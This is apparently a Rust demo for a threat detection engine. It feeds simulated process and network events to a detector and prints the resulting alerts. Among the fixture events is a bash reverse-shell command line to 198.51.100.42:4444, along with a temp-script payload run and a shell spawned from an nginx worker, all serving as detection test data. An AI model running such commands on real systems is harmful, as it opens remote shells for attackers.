use chrono::{Duration, Utc};
use detection_engine::{DetectionEngine, SecurityEvent};

fn main() {
    println!("=== PROJECT AEGIS Threat Detection Engine Demo ===\n");

    let mut engine = DetectionEngine::new(5, 10);
    let now = Utc::now();

    let simulated_stream = vec![
        SecurityEvent::ProcessStarted {
            timestamp: now,
            pid: 2101,
            ppid: 1800,
            uid: 1000,
            name: "ls".into(),
            exe: Some("/usr/bin/ls".into()),
            cmdline: "ls -la /tmp".into(),
        },
        SecurityEvent::ProcessStarted {
            timestamp: now + Duration::seconds(1),
            pid: 2104,
            ppid: 2100,
            uid: 1000,
            name: "bash".into(),
            exe: Some("/usr/bin/bash".into()),
            cmdline: "bash /tmp/payload.sh".into(),
        },
        SecurityEvent::ProcessStarted {
            timestamp: now + Duration::seconds(2),
            pid: 2105,
            ppid: 2100,
            uid: 1000,
            name: "bash".into(),
            exe: Some("/usr/bin/bash".into()),
            cmdline: "bash -i >& /dev/tcp/198.51.100.42/4444 0>&1".into(),
        },
        SecurityEvent::ProcessStarted {
            timestamp: now + Duration::seconds(3),
            pid: 3100,
            ppid: 1,
            uid: 33,
            name: "nginx".into(),
            exe: Some("/usr/sbin/nginx".into()),
            cmdline: "nginx: worker process".into(),
        },
        SecurityEvent::ProcessStarted {
            timestamp: now + Duration::seconds(4),
            pid: 3101,
            ppid: 3100,
            uid: 33,
            name: "sh".into(),
            exe: Some("/usr/bin/dash".into()),
            cmdline: "sh -c whoami".into(),
        },
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(5),
            local_addr: "10.97.0.126:50101".into(),
            remote_addr: "203.0.113.10:443".into(),
            state: "ESTABLISHED".into(),
            uid: 1000,
        },
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(6),
            local_addr: "10.97.0.126:50102".into(),
            remote_addr: "203.0.113.11:443".into(),
            state: "ESTABLISHED".into(),
            uid: 1000,
        },
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(7),
            local_addr: "10.97.0.126:50103".into(),
            remote_addr: "203.0.113.12:8080".into(),
            state: "SYN_SENT".into(),
            uid: 1000,
        },
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(8),
            local_addr: "10.97.0.126:50104".into(),
            remote_addr: "203.0.113.13:8443".into(),
            state: "SYN_SENT".into(),
            uid: 1000,
        },
        SecurityEvent::NetworkConnectionOpened {
            timestamp: now + Duration::seconds(9),
            local_addr: "10.97.0.126:50105".into(),
            remote_addr: "203.0.113.14:9001".into(),
            state: "ESTABLISHED".into(),
            uid: 1000,
        },
    ];

    for event in simulated_stream {
        for alert in engine.process_event(event) {
            println!("{}", serde_json::to_string_pretty(&alert).unwrap());
        }
    }
}
